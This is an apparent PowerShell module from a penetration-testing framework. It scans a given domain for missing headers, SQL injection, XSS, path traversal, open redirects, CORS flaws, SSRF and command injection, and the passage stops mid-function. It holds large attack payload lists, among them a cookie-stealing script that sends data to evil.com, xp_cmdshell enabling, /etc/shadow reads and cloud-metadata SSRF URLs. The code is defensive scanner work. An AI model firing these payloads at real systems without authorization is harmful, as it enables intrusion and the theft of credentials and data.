#requires -Version 5.1
# PEN Framework - Web Vulnerability Scanner Module

$Script:BaselineLengths = @{}

function Start-WebScan {
    param([string]$Domain, [switch]$NoDirEnum)
    Write-Log "Starting web vulnerability scan on $Domain" -Color "Cyan" -Prefix "*"

    $findings = @()
    $baseUrls = @("https://$Domain", "http://$Domain")

    foreach ($baseUrl in $baseUrls) {
        Write-Log "Testing: $baseUrl" -Color "Yellow"

        $findings += Invoke-HeaderAudit -Url $baseUrl -Domain $Domain
        $findings += Invoke-SQLiScan -Url $baseUrl -Domain $Domain
        $findings += Invoke-XSSScan -Url $baseUrl -Domain $Domain
        $findings += Invoke-PathTraversal -Url $baseUrl -Domain $Domain
        $findings += Invoke-OpenRedirect -Url $baseUrl -Domain $Domain
        $findings += Invoke-CORSTest -Url $baseUrl -Domain $Domain
        if (-not $NoDirEnum) { $findings += Invoke-DirEnum -Url $baseUrl -Domain $Domain }
        $findings += Invoke-SSRFTest -Url $baseUrl -Domain $Domain
        $findings += Invoke-CmdInjection -Url $baseUrl -Domain $Domain
        $findings += Invoke-SSTITest -Url $baseUrl -Domain $Domain
        $findings += Invoke-XXETest -Url $baseUrl -Domain $Domain
        $findings += Invoke-FileInclusion -Url $baseUrl -Domain $Domain
        $findings += Invoke-HostHeaderTest -Url $baseUrl -Domain $Domain
        $findings += Invoke-CSRFTest -Url $baseUrl -Domain $Domain
        $findings += Invoke-HTMLInjection -Url $baseUrl -Domain $Domain
        $findings += Invoke-TRPCTest -Url $baseUrl -Domain $Domain
        $findings += Invoke-IMAPSMTPInjection -Url $baseUrl -Domain $Domain
        $findings += Invoke-OpenRedirectAdvanced -Url $baseUrl -Domain $Domain
    }

    Write-Log "Web scan complete for $Domain" -Color "Green" -Prefix "*"
    return $findings
}

function Invoke-HeaderAudit {
    param([string]$Url, [string]$Domain)
    $results = @()
    $resp = Invoke-SafeRequest -Uri $Url -Timeout 10
    if (-not $resp) { return $results }

    $checks = @(
        @{header="Strict-Transport-Security"; severity="High"; finding="Missing HSTS header"; risk="SSL stripping attacks"}
        @{header="X-Content-Type-Options"; severity="High"; finding="Missing X-Content-Type-Options"; risk="MIME sniffing attacks"}
        @{header="X-Frame-Options"; severity="High"; finding="Missing X-Frame-Options"; risk="Clickjacking attacks"}
        @{header="Content-Security-Policy"; severity="Medium"; finding="Missing CSP header"; risk="XSS and data injection attacks"}
        @{header="X-XSS-Protection"; severity="Medium"; finding="Missing X-XSS-Protection"; risk="Reflected XSS attacks in older browsers"}
        @{header="Referrer-Policy"; severity="Low"; finding="Missing Referrer-Policy"; risk="Referer header leakage"}
        @{header="Permissions-Policy"; severity="Low"; finding="Missing Permissions-Policy"; risk="Browser feature abuse"}
        @{header="Access-Control-Allow-Origin"; severity="Info"; finding="CORS not explicitly configured"; risk="Cross-origin access"}
    )

    foreach ($check in $checks) {
        $present = $false
        foreach ($h in $resp.Headers.Keys) {
            if ($h -like "*$($check.header)*") { $present = $true; break }
        }
        if (-not $present) {
            $results += Add-Finding -Type "Security Header" -Severity $check.severity -Domain $Domain -Url $Url -Finding $check.finding -Detail "$($check.finding) - risk of $($check.risk)" -Recommendation "Add the $($check.header) header to server configuration" -Confidence 95
        }
    }

    if ($resp.Headers["Server"]) {
        $results += Add-Finding -Type "Information Disclosure" -Severity "Low" -Domain $Domain -Url $Url -Finding "Server header: $($resp.Headers['Server'])" -Detail "Reveals server technology" -Recommendation "Obfuscate or remove Server header" -Confidence 90
    }
    if ($resp.Headers["X-Powered-By"]) {
        $results += Add-Finding -Type "Information Disclosure" -Severity "Low" -Domain $Domain -Url $Url -Finding "X-Powered-By: $($resp.Headers['X-Powered-By'])" -Detail "Reveals technology stack" -Recommendation "Remove X-Powered-By header" -Confidence 90
    }

    # Cookie security check
    if ($resp.Headers["Set-Cookie"]) {
        foreach ($cookie in $resp.Headers["Set-Cookie"]) {
            if ($cookie -notmatch "HttpOnly") {
                $results += Add-Finding -Type "Insecure Cookie" -Severity "Medium" -Domain $Domain -Url $Url -Finding "Cookie missing HttpOnly flag" -Detail "Cookie: $cookie" -Recommendation "Set HttpOnly flag on cookies" -Confidence 85
            }
            if ($cookie -notmatch "Secure") {
                $results += Add-Finding -Type "Insecure Cookie" -Severity "Medium" -Domain $Domain -Url $Url -Finding "Cookie missing Secure flag" -Detail "Cookie: $cookie" -Recommendation "Set Secure flag on cookies" -Confidence 85
            }
            if ($cookie -notmatch "SameSite") {
                $results += Add-Finding -Type "Insecure Cookie" -Severity "Low" -Domain $Domain -Url $Url -Finding "Cookie missing SameSite attribute" -Detail "Cookie: $cookie" -Recommendation "Set SameSite attribute on cookies" -Confidence 70
            }
        }
    }

    return $results
}

function Invoke-SQLiScan {
    param([string]$Url, [string]$Domain)
    $results = @()
    $payloads = @(
        @{payload="'"; type="Error-based"}
        @{payload="' OR '1'='1"; type="Error-based"}
        @{payload="' OR 1=1--"; type="Boolean"}
        @{payload="1' AND '1'='1"; type="Boolean"}
        @{payload="1' AND '1'='2"; type="Boolean"}
        @{payload="' UNION SELECT NULL--"; type="Union"}
        @{payload="' UNION SELECT 1,2,3--"; type="Union"}
        @{payload="' UNION SELECT 1,2,3,4,5--"; type="Union"}
        @{payload="' UNION SELECT @@version,2,3,4,5--"; type="Union"}
        @{payload="' UNION SELECT database(),user(),version(),@@hostname,@@datadir--"; type="Union"}
        @{payload="' UNION SELECT NULL,NULL,NULL,NULL,NULL--"; type="Union"}
        @{payload="' UNION ALL SELECT 1,2,3,4,5--"; type="Union"}
        @{payload="' UNION SELECT 1,2,3,4,5 FROM dual--"; type="Union"}
        @{payload="' WAITFOR DELAY '0:0:5'--"; type="Time-based"}
        @{payload="1' OR SLEEP(5)--"; type="Time-based"}
        @{payload="' OR SLEEP(5)='"; type="Time-based"}
        @{payload="1' AND SLEEP(5)--"; type="Time-based"}
        @{payload="' OR pg_sleep(5)--"; type="Time-based"}
        @{payload="' OR BENCHMARK(5000000,MD5(1))--"; type="Time-based"}
        @{payload="1' AND BENCHMARK(5000000,MD5(1))--"; type="Time-based"}
        @{payload="' OR DBMS_PIPE.RECEIVE_MESSAGE('a',5)--"; type="Time-based"}
        @{payload="admin'--"; type="Auth Bypass"}
        @{payload="admin' OR '1'='1"; type="Auth Bypass"}
        @{payload="admin' OR '1'='1'--"; type="Auth Bypass"}
        @{payload="' OR '1'='1' /*"; type="Comment"}
        @{payload="%27 OR 1=1--"; type="URL Encoded"}
        @{payload="%2527 OR 1=1--"; type="Double URL"}
        @{payload="' OR 1=1#"; type="MySQL Comment"}
        @{payload="' OR 1=1-- -"; type="MySQL Dash"}
        @{payload="' OR 1=1);--"; type="Closing Paren"}
        @{payload="')); OR 1=1--"; type="Double Closing"}
        @{payload="`' OR 1=1--"; type="Backtick"}
        @{payload="\\' OR 1=1--"; type="Backslash Escape"}
        @{payload="'; EXEC xp_cmdshell('dir')--"; type="MSSQL RCE"}
        @{payload="'; EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell('dir')--"; type="MSSQL Enable"}
        @{payload="' OR 1=1 INTO OUTFILE '/tmp/evil.txt'--"; type="MySQL OUTFILE"}
        @{payload="' OR LOAD_FILE('/etc/passwd')--"; type="MySQL LOAD_FILE"}
        @{payload="' UNION SELECT @@GLOBAL.VERSION,2,3,4,5--"; type="MySQL Global"}
        @{payload="1' ORDER BY 1--"; type="Order By Column"}
        @{payload="1' ORDER BY 100--"; type="Order By Detect"}
        @{payload="1' GROUP BY 1,2,3,4,5--"; type="Group By"}
        @{payload="' HAVING 1=1--"; type="Having Clause"}
        @{payload="'; SELECT * FROM users--"; type="Subquery"}
        @{payload="' UNION SELECT * FROM information_schema.tables--"; type="Schema Tables"}
        @{payload="' UNION SELECT column_name FROM information_schema.columns--"; type="Schema Columns"}
        @{payload="' UNION SELECT table_name,column_name FROM information_schema.columns--"; type="Schema Both"}
        @{payload="1' AND (SELECT COUNT(*) FROM users)>0--"; type="Table Exists"}
        @{payload="'/**/OR/**/1=1--"; type="Comment Obfuscation"}
        @{payload="'/*!OR*/1=1--"; type="MySQL Comment"}
        @{payload="'/*!50000OR*/1=1--"; type="MySQL Version Comment"}
        @{payload="%bf%27 OR 1=1--"; type="Multibyte Bypass"}
        @{payload="%df%27 OR 1=1--"; type="GBK Bypass"}
        @{payload="' OR '1'='1' --+"; type="MySQL Plus"}
        @{payload="' OR '1'='1'/*"; type="C-style Comment"}
        @{payload="' OR '1'='1'-- "; type="Trailing Space"}
        @{payload="' OR 1=1 LIMIT 1--"; type="Limit Bypass"}
        @{payload="' UNION SELECT @@VERSION,@@SERVERNAME,DB_NAME(),USER_NAME(),CURRENT_USER--"; type="MSSQL Enumerate"}
        @{payload="'; SHOW TABLES;--"; type="MySQL Show Tables"}
        @{payload="'; SHOW COLUMNS FROM users;--"; type="MySQL Show Columns"}
        @{payload="1' AND 1=0 UNION SELECT 1,2,3,4,5--"; type="Union False"}
        @{payload="' AND MID(VERSION(),1,1)='5'--"; type="Version Fingerprint"}
        @{payload="' AND MID(VERSION(),1,1)='8'--"; type="Version Fingerprint v8"}
        @{payload="1' AND IF(1=1,SLEEP(2),0)--"; type="MySQL IF Sleep"}
        @{payload="1' AND IF(1=2,SLEEP(2),0)--"; type="MySQL IF Sleep False"}
    )

    if ($Url -match "\?") {
        $parsed = [System.Uri]$Url
        if ($parsed.Query) {
            $q = $parsed.Query.TrimStart('?')
            $pairs = $q -split '&'
            foreach ($pair in $pairs) {
                $kv = $pair -split '=', 2
                if ($kv.Count -eq 2) {
                    foreach ($p in $payloads) {
                        $encoded = [System.Net.WebUtility]::UrlEncode($p.payload)
                        $testUrl = $Url -replace [regex]::Escape($kv[1]), $encoded
                        $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 8

                        if ($resp) {
                            $body = if ($resp.Content) { $resp.Content } else { "" }

                            # Error-based detection
                            if ($body -match "(SQL syntax|MySQL|ORA-[0-9]{5}|SQLITE|syntax error|unclosed quotation|Warning: mysql|Microsoft OLE DB|PDOException|psql|PostgreSQL.*ERROR|SQLSTATE|ORA|Microsoft OLE DB|Incorrect syntax|unclosed|quoted string not properly terminated|You have an error in your SQL)") {
                                Write-Log "SQLi detected on '$($kv[0])': $($p.type)" -Color "Red" -Prefix "!"
                                $results += Add-Finding -Type "SQL Injection" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "SQL Injection ($($p.type)) on parameter '$($kv[0])'" -Detail "Payload: $($p.payload)" -Recommendation "Use parameterized queries and input validation" -Confidence 90
                                break
                            }

                            # Boolean-based
                            if ($p.type -eq "Boolean") {
                                $length = if ($resp.RawContentLength) { $resp.RawContentLength } else { $body.Length }
                                if (-not $Script:BaselineLengths.ContainsKey($kv[0])) {
                                    $Script:BaselineLengths[$kv[0]] = @{}
                                }
                                $Script:BaselineLengths[$kv[0]][$p.payload] = $length
                            }
                        }
                    }

                    # Boolean blind comparison
                    if ($Script:BaselineLengths.ContainsKey($kv[0])) {
                        $bl = $Script:BaselineLengths[$kv[0]]
                        if ($bl.Count -ge 2) {
                            $vals = $bl.Values | Select-Object -Unique
                            if ($vals.Count -ge 2) {
                                Write-Log "Possible boolean-based SQLi on '$($kv[0])'" -Color "Red" -Prefix "!"
                                $results += Add-Finding -Type "SQL Injection" -Severity "Critical" -Domain $Domain -Url $Url -Finding "Boolean-based SQL Injection on parameter '$($kv[0])'" -Detail "Different responses for true/false conditions" -Recommendation "Use parameterized queries" -Confidence 75
                            }
                        }
                    }
                }
            }
        }
    }
    return $results
}

function Invoke-XSSScan {
    param([string]$Url, [string]$Domain)
    $results = @()
    $payloads = @(
        '<script>alert(1)</script>',
        '<img src=x onerror=alert(1)>',
        '<svg onload=alert(1)>',
        '<body onload=alert(1)>',
        'javascript:alert(1)',
        '"><script>alert(1)</script>',
        "'><script>alert(1)</script>",
        '<scr<script>ipt>alert(1)</scr</script>ipt>',
        '<script>fetch("https://evil.com/"+document.cookie)</script>',
        '"><img src=x onerror=alert(1)>',
        '<script src=//evil.com/xss.js></script>',
        '-alert(1)-',
        ';alert(1);',
        '"><svg onload=alert(1)>',
        "'-alert(1)-'",
        '{%22alert(1)%22}',
        '<img src=x onerror=eval(atob("YWxlcnQoMSk="))>',
        '"/onmouseover=alert(1)//',
        '<details open ontoggle=alert(1)>',
        '<input autofocus onfocus=alert(1)>',
        '<object data="javascript:alert(1)">',
        '<embed src="javascript:alert(1)">',
        '<a href="javascript:alert(1)">click</a>',
        '<iframe src="javascript:alert(1)">',
        '<div style="background:url(javascript:alert(1))">',
        '<table background="javascript:alert(1)">',
        '<math><mtext><table><mglyph><svg><mtext><table><mglyph><svg><table><mglyph><svg><script>alert(1)</script>',
        '<d3v onmouseover="alert(1)">',
        '<svg onload=alert(1)//',
        '<svg/onload=alert(1)>',
        '<svg onload=alert(1)//>',
        '<svg/onload=confirm(1)>',
        '<svg/onload=prompt(1)>',
        '<img src=x onerror=confirm(1)>',
        '<img src=x onerror=prompt(1)>',
        '<img src=1 onerror=eval("a"+"lert(1)")>',
        '<img src=1 onerror=eval("\141\154\145\162\164(1)")>',
        '<img src=1 onerror=eval(atob("YWxlcnQoMSk="))>',
        '<img src=1 onerror=window["al\u0065rt"](1)>',
        '<img src=1 onerror=with(document)alert(cookie)>',
        '<img src=x onerror=\x61\x6c\x65\x72\x74\x28\x31\x29>',
        '<img src="x" onerror="&#0000106&#0000097&#0000118&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000049&#0000041">',
        '<img src=1 onerror=setTimeout("alert(1)",0)>',
        '<img src=1 onerror=setTimeout(String.fromCharCode(97,108,101,114,116,40,49,41),0)>',
        '<script>eval("al"+"ert(1)")</script>',
        '<script>eval(atob("YWxlcnQoMSk="))</script>',
        '<script>\\u0061lert(1)</script>',
        '<script>\\x61lert(1)</script>',
        '<SCRIPT>alert(1)</SCRIPT>',
        '<ScRiPt>alert(1)</ScRiPt>',
        '<script/x>alert(1)</script>',
        '<Script.>alert(1)</script>',
        '<SCRIPT/XSS\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20\\x20PS>alert(1)</SCRIPT>',
        '<script>alert(String.fromCharCode(49))</script>',
        '<script src=data:text/javascript,alert(1)></script>',
        '<script src=data:;base64,YWxlcnQoMSk=></script>',
        '<script>window.alert(1)</script>',
        '<script>parent.alert(1)</script>',
        '<script>top.alert(1)</script>',
        '<script>self.alert(1)</script>',
        '<script>frames.alert(1)</script>',
        '<script>opener.alert(1)</script>',
        '<script>this.alert(1)</script>',
        '<script>//<![CDATA[alert(1)//]]></script>',
        '<script><!--alert(1)--></script>',
        '<script><!\\x2d\\x2dalert(1)\\x2d\\x2d></script>',
        '<script>window["al"+"ert"](1)</script>',
        '<script>window["\\u0061lert"](1)</script>',
        '<script>window["\\x61lert"](1)</script>',
        '<script>window["al\\x65rt"](1)</script>',
        '<script>eval.call(null,"alert(1)")</script>',
        '<script>eval.call(window,"alert(1)")</script>',
        '<script>window.eval("alert(1)")</script>',
        '<script>self.eval("alert(1)")</script>',
        '<script>this.eval("alert(1)")</script>',
        '<script>\\u0065val("alert(1)")</script>',
        '<\\x73\\x63\\x72\\x69\\x70\\x74>alert(1)</\\x73\\x63\\x72\\x69\\x70\\x74>',
        '\\<script>alert(1)</script>',
        '<script>$(\\"<script>alert(1)<\\/script>\\")</script>',
        '<script>\\$("<script>alert(1)<\\/script>")</script>',
        '<!--<script>alert(1)</script>-->',
        '<!--[if IE]><script>alert(1)</script><![endif]-->',
        '<style onload=alert(1)>',
        '<link rel=import href="javascript:alert(1)">',
        '<video src=x onerror=alert(1)>',
        '<audio src=x onerror=alert(1)>',
        '<source src=x onerror=alert(1)>',
        '<track src=x onerror=alert(1)>',
        '<video poster=x onerror=alert(1)>',
        '<embed src=x onerror=alert(1)>',
        '<object data=x onerror=alert(1)>',
        '<body background=x onerror=alert(1)>',
        '<table background=x onerror=alert(1)>',
        '<div contextmenu=x onerror=alert(1)>',
        '<div ondragstart=alert(1) draggable=true>DRAG',
        '<marquee onstart=alert(1)>',
        '<marquee loop=1 onfinish=alert(1)>',
        '<isindex type=image src=x onerror=alert(1)>',
        '<input type=text value=autofocus onfocus=alert(1)>',
        '<select autofocus onfocus=alert(1)>',
        '<textarea autofocus onfocus=alert(1)>',
        '<keygen autofocus onfocus=alert(1)>',
        '<script>Function("alert(1)")()</script>',
        '<script>new Function`alert(1)```</script>',
        '<script>setTimeout("alert(1)")</script>',
        '<script>setInterval("alert(1)",1000)</script>',
        '<script>setImmediate("alert(1)")</script>',
        '<script>requestAnimationFrame(function(){ alert(1) })</script>',
        '<script>onload=function(){alert(1)}</script>',
        '<script>window.onerror=function(){alert(1)};x</script>',
        '<svg/onload=location="javascript:alert(1)">',
        '<svg/onload=this.getAttribute`x`>',
        '<svg><desc><![CDATA[</desc><script>alert(1)</script>]]></svg>',
        '<link rel="stylesheet" href="javascript:alert(1)">'
    )

    if ($Url -match "\?") {
        $parsed = [System.Uri]$Url
        if ($parsed.Query) {
            $q = $parsed.Query.TrimStart('?')
            $pairs = $q -split '&'
            foreach ($pair in $pairs) {
                $kv = $pair -split '=', 2
                if ($kv.Count -eq 2) {
                    foreach ($payload in $payloads) {
                        $encoded = [System.Net.WebUtility]::UrlEncode($payload)
                        $testUrl = $Url -replace [regex]::Escape($kv[1]), $encoded
                        $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 5

                        if ($resp -and $resp.Content) {
                            $body = $resp.Content
                            if ($body -match [regex]::Escape($payload)) {
                                Write-Log "Reflected XSS on '$($kv[0])'" -Color "Red" -Prefix "!"
                                $results += Add-Finding -Type "Cross-Site Scripting (XSS)" -Severity "High" -Domain $Domain -Url $testUrl -Finding "Reflected XSS in parameter '$($kv[0])'" -Detail "Payload '$payload' reflected unencoded" -Recommendation "Encode output, implement CSP header" -Confidence 90
                                break
                            }
                            # Partial reflection (some chars filtered)
                            $reflected = $body -match [regex]::Escape(($payload.Substring(0, [Math]::Min(5, $payload.Length))))
                            if ($reflected) {
                                Write-Log "Possible XSS filter bypass on '$($kv[0])'" -Color "Yellow" -Prefix "?"
                                $results += Add-Finding -Type "Cross-Site Scripting (XSS)" -Severity "Medium" -Domain $Domain -Url $testUrl -Finding "Possible XSS (partial reflection) in '$($kv[0])'" -Detail "Partial payload reflection detected" -Recommendation "Investigate if filters can be bypassed" -Confidence 50
                            }
                        }
                    }
                }
            }
        }
    }

    # Form-based XSS detection
    if (-not ($Url -match "\?")) {
        $resp = Invoke-SafeRequest -Uri $Url -Timeout 10
        if ($resp -and $resp.Content -match '<form') {
            Write-Log "Forms detected on $Url - manual testing recommended" -Color "Yellow" -Prefix ">"
        }
    }

    return $results
}

function Invoke-PathTraversal {
    param([string]$Url, [string]$Domain)
    $results = @()
    $payloads = @(
        @{path="../../../etc/passwd"; indicator="root:"; os="Unix"}
        @{path="..\..\..\windows\win.ini"; indicator="[fonts]"; os="Windows"}
        @{path="../../../../etc/passwd"; indicator="root:"; os="Unix"}
        @{path="../../../etc/shadow"; indicator="root:"; os="Unix"}
        @{path="..\..\..\..\windows\system32\drivers\etc\hosts"; indicator="127.0.0.1"; os="Windows"}
        @{path="%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd"; indicator="root:"; os="Unix"}
        @{path="%252e%252e%252f%252e%252e%252fetc/passwd"; indicator="root:"; os="Unix (Double URL)"}
        @{path="....//....//....//etc/passwd"; indicator="root:"; os="Unix"}
        @{path="..%252f..%252f..%252fetc/passwd"; indicator="root:"; os="Unix"}
        @{path="../../../windows/win.ini"; indicator="[fonts]"; os="Windows"}
    )

    if ($Url -match "\?") {
        $parsed = [System.Uri]$Url
        if ($parsed.Query) {
            $q = $parsed.Query.TrimStart('?')
            $pairs = $q -split '&'
            foreach ($pair in $pairs) {
                $kv = $pair -split '=', 2
                if ($kv.Count -eq 2) {
                    foreach ($p in $payloads) {
                        $encoded = [System.Net.WebUtility]::UrlEncode($p.path)
                        $testUrl = $Url -replace [regex]::Escape($kv[1]), $encoded
                        $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 5
                        if ($resp -and $resp.Content -match $p.indicator) {
                            Write-Log "Path traversal on '$($kv[0])' - $($p.os)" -Color "Red" -Prefix "!"
                            $results += Add-Finding -Type "Path Traversal" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "Path traversal in parameter '$($kv[0])' ($($p.os))" -Detail "Payload: $($p.path) - Indicator: $($p.indicator)" -Recommendation "Sanitize file path inputs, use whitelist" -Confidence 90
                            break
                        }
                    }
                }
            }
        }
    }
    return $results
}

function Invoke-OpenRedirect {
    param([string]$Url, [string]$Domain)
    $results = @()
    $redirectParams = @("url","redirect","return","next","target","dest","destination","redirect_uri","redirect_url","continue","to","out","view","dir","location","path","page","link","redirectTo","Redirect","redirect-to","goto","domain","site","host","path","file","folder","document","up","submit","action","returnto","return_to","returnUrl","ReturnUrl","service","forward","forwardTo","decode","reference","referer","referrer","back","cancel","callback","href","ref","src","load","read","view","file","folder","download","upload","ajax","src","source")
    $testPayloads = @("//evil.com","https://evil.com","//evil.com/","/\\evil.com","@evil.com","https://evil.com/","//evil.com%2f..","////evil.com")

    if ($Url -match "\?") {
        $parsed = [System.Uri]$Url
        if ($parsed.Query) {
            $q = $parsed.Query.TrimStart('?')
            $pairs = $q -split '&'
            foreach ($pair in $pairs) {
                $kv = $pair -split '=', 2
                if ($kv.Count -eq 2 -and $kv[0].ToLower() -in $redirectParams) {
                    foreach ($payload in $testPayloads) {
                        $encoded = [System.Net.WebUtility]::UrlEncode($payload)
                        $testUrl = $Url -replace [regex]::Escape($kv[1]), $encoded
                        $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 8 -Headers @{"User-Agent"="Mozilla/5.0 (Windows NT 10.0; Win64; x64) Stealth-Ops/v5.1"}
                        if ($resp -and $resp.StatusCode -in @(301,302,303,307,308)) {
                            $loc = if ($resp.Headers -and $resp.Headers["Location"]) { $resp.Headers["Location"] }
                            if ($loc -and $loc -match "^(//|https?://)" -and $loc -notmatch [regex]::Escape($Domain)) {
                                Write-Log "Open redirect via '$($kv[0])' -> $loc" -Color "Red" -Prefix "!"
                                $results += Add-Finding -Type "Open Redirect" -Severity "Medium" -Domain $Domain -Url $testUrl -Finding "Open redirect via parameter '$($kv[0])'" -Detail "Redirects to: $loc" -Recommendation "Validate redirect URLs against whitelist" -Confidence 85
                                break
                            }
                        }
                    }
                }
            }
        }
    }
    return $results
}

function Invoke-CORSTest {
    param([string]$Url, [string]$Domain)
    $results = @()
    $testOrigins = @("https://evil.com", "https://evil.com/", "null", "https://$Domain.evil.com")
    foreach ($origin in $testOrigins) {
        $resp = Invoke-SafeRequest -Uri $Url -Headers @{"Origin"=$origin} -Timeout 8
        if ($resp -and $resp.Headers["Access-Control-Allow-Origin"]) {
            $acao = ($resp.Headers["Access-Control-Allow-Origin"] -join ", ")
            if ($acao -eq "*") {
                $results += Add-Finding -Type "CORS Misconfiguration" -Severity "High" -Domain $Domain -Url $Url -Finding "CORS wildcard origin" -Detail "Access-Control-Allow-Origin: *" -Recommendation "Restrict CORS to specific origins" -Confidence 95
            }
            elseif ($acao -match [regex]::Escape($origin)) {
                $results += Add-Finding -Type "CORS Misconfiguration" -Severity "High" -Domain $Domain -Url $Url -Finding "CORS origin reflection" -Detail "Reflects Origin header: $acao" -Recommendation "Whitelist origins instead of reflecting" -Confidence 90
            }
            if ($resp.Headers["Access-Control-Allow-Credentials"] -eq "true" -and $acao -ne $null) {
                $results += Add-Finding -Type "CORS Misconfiguration" -Severity "High" -Domain $Domain -Url $Url -Finding "CORS with credentials allowed" -Detail "ACAO: $acao with Allow-Credentials: true" -Recommendation "Disable credentials for cross-origin" -Confidence 85
            }
        }
    }
    return $results
}

function Invoke-DirEnum {
    param([string]$Url, [string]$Domain)
    $results = @()
    $wl = Join-Path $global:SOBaseDir "Wordlists\paths.txt"
    $paths = if (Test-Path $wl) { Get-Content $wl } else { @("/admin","/login","/api","/.env") }
    if ($paths.Count -eq 0) { return $results }

    Write-Log "Directory enumeration: $($paths.Count) paths" -Color "Cyan" -Prefix "*"

    $batchSize = 25
    for ($start = 0; $start -lt $paths.Count; $start += $batchSize) {
        $batch = $paths[$start..[Math]::Min($start + $batchSize - 1, $paths.Count - 1)]

        foreach ($path in $batch) {
            $fullUrl = $Url.TrimEnd('/') + $path.Trim()
            $r = Invoke-SafeRequest -Uri $fullUrl -Timeout 5 -MaximumRedirection 0
            if ($r) {
                $status = $r.StatusCode
                if ($status -eq 200) {
                    Write-Log "Found: $($path.Trim()) (200)" -Color "Green" -Prefix "+"
                    $sev = if ($path -match '\.(env|git|sql|zip|bak|conf|pem|key|cert|pfx|config|yml|yaml|json)$') { "High" } else { "Medium" }
                    $results += Add-Finding -Type "Exposed Path" -Severity $sev -Domain $Domain -Url $fullUrl -Finding "Exposed path: $($path.Trim())" -Detail "HTTP 200" -Recommendation "Remove or restrict access to this path" -Confidence 85
                }
                elseif ($status -notin @(301,302,303,307,308,404,410,429,503) -and $status -gt 0) {
                    Write-Log "Interesting: $($path.Trim()) ($status)" -Color "Yellow" -Prefix "?"
                    $results += Add-Finding -Type "Exposed Path" -Severity "Low" -Domain $Domain -Url $fullUrl -Finding "Non-404 response: $($path.Trim()) (HTTP $status)" -Detail "Investigating further recommended" -Recommendation "Verify if path should be accessible" -Confidence 60
                }
            }
        }

        $pct = [math]::Min(100, [math]::Round(($start + $batchSize) / $paths.Count * 100))
        Write-Progress -Activity "Directory Enumeration $Url" -Status "$pct% - $($batch.Count) paths" -PercentComplete $pct
    }
    Write-Progress -Activity "Directory Enumeration $Url" -Completed
    return $results
}

function Invoke-SSRFTest {
    param([string]$Url, [string]$Domain)
    $results = @()
    $collabUrl = "https://example.com/ssrf-" + (Get-Random -Max 99999)
    $ssrfParams = @("url","u","file","filename","image","img","src","source","link","href","load","read","view","download","upload","ajax","path","dest","redirect","uri","val","validate","domain","host","port","data","site","page","folder","document","callback","return","rest")
    $payloads = @(
        "http://127.0.0.1:80",
        "http://localhost:80",
        "http://[::1]:80",
        "http://0.0.0.0:80",
        "http://169.254.169.254/latest/meta-data/",
        "http://127.0.0.1:8080",
        "http://localhost:8080",
        "file:///etc/passwd",
        "file:///C:/windows/win.ini",
        "http://10.0.0.1:80",
        "http://172.16.0.1:80",
        "http://192.168.1.1:80",
        "dict://127.0.0.1:6379",
        "gopher://127.0.0.1:6379",
        "ftp://127.0.0.1:21"
    )

    if ($Url -match "\?") {
        $parsed = [System.Uri]$Url
        if ($parsed.Query) {
            $q = $parsed.Query.TrimStart('?')
            $pairs = $q -split '&'
            foreach ($pair in $pairs) {
                $kv = $pair -split '=', 2
                if ($kv.Count -eq 2 -and $kv[0].ToLower() -in $ssrfParams) {
                    foreach ($payload in $payloads) {
                        $encoded = [System.Net.WebUtility]::UrlEncode($payload)
                        $testUrl = $Url -replace [regex]::Escape($kv[1]), $encoded
                        $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 10
                        if ($resp -and $resp.Content -match "(root:|\[fonts\]|meta-data|127\.0\.0\.1|localhost)") {
                            Write-Log "SSRF detected on '$($kv[0])'" -Color "Red" -Prefix "!"
                            $results += Add-Finding -Type "SSRF" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "SSRF in parameter '$($kv[0])'" -Detail "Payload: $payload" -Recommendation "Validate and restrict URLs to whitelist" -Confidence 80
                            break
                        }
                    }
                }
            }
        }
    }
    return $results
}

function Invoke-CmdInjection {
    param([string]$Url, [string]$Domain)
    $results = @()
    $cmdParams = @("cmd","command","exec","execute","run","ping","traceroute","nslookup","host","whoami","id","dir","ls","pwd","cat","more","less","tail","head","curl","wget","netcat","nc","bash","sh","powershell","cmd.exe","system","shell","debug","config","configure","reboot","shutdown","restart","service","start","stop","restart")
    $payloads = @(
        @{cmd="; ping -n 1 127.0.0.1"; type="Semicolon"}
        @{cmd="| ping -n 1 127.0.0.1"; type="Pipe"}
        @{cmd="&& ping -n 1 127.0.0.1"; type="AND"}
        @{cmd="|| ping -n 1 127.0.0.1"; type="OR"}
        @{cmd="`ping -n 1 127.0.0.1"; type="Backtick"}
        @{cmd="$(ping -n 1 127.0.0.1)"; type="Subshell"}
        @{cmd="%0aping -n 1 127.0.0.1"; type="URL Line Feed"}
        @{cmd="; echo INJECTIONTEST"; type="Echo Test"}
        @{cmd="| echo INJECTIONTEST"; type="Echo Pipe"}
        @{cmd="&& echo INJECTIONTEST"; type="Echo AND"}
    )

    if ($Url -match "\?") {
        $parsed = [System.Uri]$Url
        if ($parsed.Query) {
            $q = $parsed.Query.TrimStart('?')
            $pairs = $q -split '&'
            foreach ($pair in $pairs) {
                $kv = $pair -split '=', 2
                if ($kv.Count -eq 2 -and $kv[0].ToLower() -in $cmdParams) {
                    foreach ($p in $payloads) {
                        $encoded = [System.Net.WebUtility]::UrlEncode($p.cmd)
                        $testUrl = $Url -replace [regex]::Escape($kv[1]), $encoded
                        $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 10
                        if ($resp -and $resp.Content) {
                            if ($resp.Content -match "INJECTIONTEST|PING|TTL=|bytes from") {
                                Write-Log "Cmd injection on '$($kv[0])'" -Color "Red" -Prefix "!"
